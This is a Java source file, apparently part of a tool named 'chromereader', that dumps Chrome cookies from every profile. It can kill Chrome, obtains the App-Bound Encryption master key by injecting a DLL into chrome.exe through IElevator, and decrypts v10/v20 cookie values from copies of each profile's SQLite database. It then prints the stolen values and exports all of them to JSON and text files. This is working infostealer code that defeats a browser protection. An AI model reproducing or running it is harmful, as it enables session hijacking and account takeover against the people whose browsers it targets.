package com.chromereader.cookies;

import com.chromereader.abe.ChromeAbeInjector;
import com.chromereader.crypto.ChromeOsCrypt;
import com.chromereader.export.DataExporter;
import com.chromereader.model.CookieEntry;
import com.chromereader.util.ChromePaths;
import com.chromereader.util.ChromeProcessKill;
import com.chromereader.util.FileUtils;
import com.chromereader.util.TablePrinter;
import com.chromereader.util.TimeUtils;

import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;
import java.time.LocalDateTime;
import java.time.format.DateTimeFormatter;
import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.PreparedStatement;
import java.sql.ResultSet;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;

/**
 * Читает куки из всех профилей SQLite и расшифровывает v10/v20 через App-Bound ключ.
 */
public final class CookieDumper {

    /** Сколько строк показать в консоли (экспорт пишет все). */
    private static final int MAX_PRINT = 250;

    public void run(String[] args) throws Exception {
        boolean kill = false;
        Path outBase = null;
        List<String> positional = new ArrayList<>();
        for (int i = 0; i < args.length; i++) {
            String a = args[i];
            if ("--kill".equalsIgnoreCase(a)) {
                kill = true;
            } else if ("--no-kill".equalsIgnoreCase(a)) {
                kill = false;
            } else if ("-o".equalsIgnoreCase(a) && i + 1 < args.length) {
                outBase = Path.of(args[++i]);
            } else if (!a.startsWith("-")) {
                positional.add(a);
            }
        }

        String domainFilter = positional.size() > 0 ? positional.get(0).toLowerCase(Locale.ROOT) : null;
        String nameFilter = positional.size() > 1 ? positional.get(1).toLowerCase(Locale.ROOT) : null;

        if (kill) {
            System.out.println("Завершение Chrome…");
            ChromeProcessKill.KillResult kr = ChromeProcessKill.killAll();
            System.out.println(kr.message());
        }

        List<String> profiles = ChromePaths.listProfiles();
        if (profiles.isEmpty()) {
            throw new IllegalStateException("Профили Chrome не найдены");
        }
        System.out.println("Профили (" + profiles.size() + "): " + String.join(", ", profiles));

        Path chromeExe = ChromePaths.chromeExe();
        Path localState = ChromePaths.localStateFile();

        System.out.println("Получение ABE master key через IElevator (chrome.exe + DLL)…");
        ChromeAbeInjector.AbeKey abe = ChromeAbeInjector.extractKey(chromeExe, localState);
        if (abe.key32() == null) {
            throw new IllegalStateException("ABE key failed: " + abe.message());
        }
        System.out.println("ABE ключ получен (32 байта).");

        List<CookieEntry> cookies = new ArrayList<>();
        Path tmp = Files.createTempDirectory("chrome-cookies-");
        try {
            for (String profile : profiles) {
                Path src = ChromePaths.cookiesDb(profile);
                if (!Files.isRegularFile(src)) {
                    System.out.println("  " + profile + ": нет Cookies");
                    continue;
                }
                Path dbCopy = tmp.resolve(profile.replaceAll("[\\\\/:*?\"<>|\\s]", "_") + "-Cookies");
                FileUtils.copySqliteFamilyWithRetry(src, dbCopy,
                        Duration.ofSeconds(90), profile + "/Cookies");

                try (Connection conn = DriverManager.getConnection("jdbc:sqlite:" + dbCopy)) {
                    List<CookieEntry> part = query(conn, domainFilter, nameFilter, localState, abe.key32(), profile);
                    long total = count(conn);
                    printStats(conn, profile);
                    System.out.println("  " + profile + ": в базе " + total
                            + ", после фильтра/decrypt: " + part.size());
                    cookies.addAll(part);
                }
            }

            System.out.println("Всего куков: " + cookies.size());
            print(cookies);

            // Полный набор всегда пишем на диск (в консоли только превью).
            Path exportRoot = outBase != null ? outBase : Path.of("output");
            Path exportDir = exportRoot.resolve("chrome-"
                    + DateTimeFormatter.ofPattern("yyyyMMdd-HHmmss").format(LocalDateTime.now()));
            DataExporter.exportAll(exportDir, cookies, List.of(), List.of(),
                    List.of(), List.of(), List.of(), List.of("Chrome"));
            System.out.println("Экспорт всех " + cookies.size() + " куков: "
                    + exportDir.toAbsolutePath()
                    + " (Chrome/<profile>/cookies.json|txt)");
        } finally {
            FileUtils.deleteRecursively(tmp);
        }
    }

    private static List<CookieEntry> query(Connection conn, String domainFilter, String nameFilter,
            Path localState, byte[] abeKey, String profile) throws Exception {
        String sql = "SELECT host_key, name, path, expires_utc, is_secure, is_httponly,"
                + " samesite, is_persistent, encrypted_value FROM cookies WHERE 1=1"
                + (domainFilter != null ? " AND lower(host_key) LIKE ?" : "")
                + (nameFilter != null ? " AND lower(name) LIKE ?" : "")
                + " ORDER BY host_key, name";
        List<CookieEntry> cookies = new ArrayList<>();
        try (PreparedStatement ps = conn.prepareStatement(sql)) {
            int idx = 1;
            if (domainFilter != null) {
                ps.setString(idx++, "%" + domainFilter + "%");
            }
            if (nameFilter != null) {
                ps.setString(idx, "%" + nameFilter + "%");
            }
            try (ResultSet rs = ps.executeQuery()) {
                while (rs.next()) {
                    byte[] blob = rs.getBytes("encrypted_value");
                    if (blob == null || blob.length == 0) {
                        continue;
                    }
                    String value = ChromeOsCrypt.decryptCookie(blob, localState, abeKey);
                    if (value == null || value.isEmpty()) {
                        continue;
                    }
                    cookies.add(new CookieEntry(
                            rs.getString("name"),
                            value,
                            rs.getString("host_key"),
                            rs.getString("path"),
                            rs.getLong("expires_utc") <= 0 ? -1
                                    : rs.getLong("expires_utc") / 1_000_000.0 - 11_644_473_600.0,
                            rs.getInt("is_httponly") != 0,
                            rs.getInt("is_secure") != 0,
                            mapSameSite(rs.getInt("samesite")),
                            rs.getInt("is_persistent") == 0,
                            profile,
                            "Chrome"));
                }
            }
        }
        return cookies;
    }

    private static long count(Connection conn) throws Exception {
        try (var st = conn.createStatement();
             var rs = st.executeQuery("SELECT COUNT(*) FROM cookies")) {
            return rs.getLong(1);
        }
    }

    private static void printStats(Connection conn, String profile) throws Exception {
        try (var st = conn.createStatement();
             var rs = st.executeQuery("SELECT CAST(substr(encrypted_value,1,3) AS TEXT) AS p,"
                     + " COUNT(*) FROM cookies GROUP BY p")) {
            List<String> parts = new ArrayList<>();
            while (rs.next()) {
                parts.add(rs.getString(1) + ": " + rs.getLong(2));
            }
            System.out.println("  " + profile + " шифрование: " + String.join(", ", parts));
        }
    }

    private static void print(List<CookieEntry> cookies) {
        List<List<String>> rows = new ArrayList<>();
        int withValue = 0;
        int shown = 0;
        for (CookieEntry c : cookies) {
            if (c.value() != null && !c.value().isBlank()) {
                withValue++;
            }
            if (shown >= MAX_PRINT) {
                continue;
            }
            shown++;
            String val = c.value();
            if (val != null && val.length() > 80) {
                val = val.substring(0, 77) + "…";
            }
            rows.add(List.of(
                    c.profile() == null || c.profile().isBlank() ? "—" : c.profile(),
                    c.domain(),
                    c.name(),
                    val == null || val.isBlank() ? "—" : val,
                    TimeUtils.formatCookieExpires(c.expires()),
                    c.flags()
            ));
        }
        TablePrinter.print(List.of("PROFILE", "DOMAIN", "NAME", "VALUE", "EXPIRES", "FLAGS"), rows);
        System.out.println("Расшифровано значений: " + withValue + " / " + cookies.size());
        if (cookies.size() > MAX_PRINT) {
            System.out.println("… в консоли первые " + MAX_PRINT + " из " + cookies.size()
                    + ". Полный набор — в файлах экспорта.");
        }
    }

    private static String mapSameSite(int value) {
        return switch (value) {
            case 0 -> "None";
            case 1 -> "Lax";
            case 2 -> "Strict";
            default -> "";
        };
    }
}
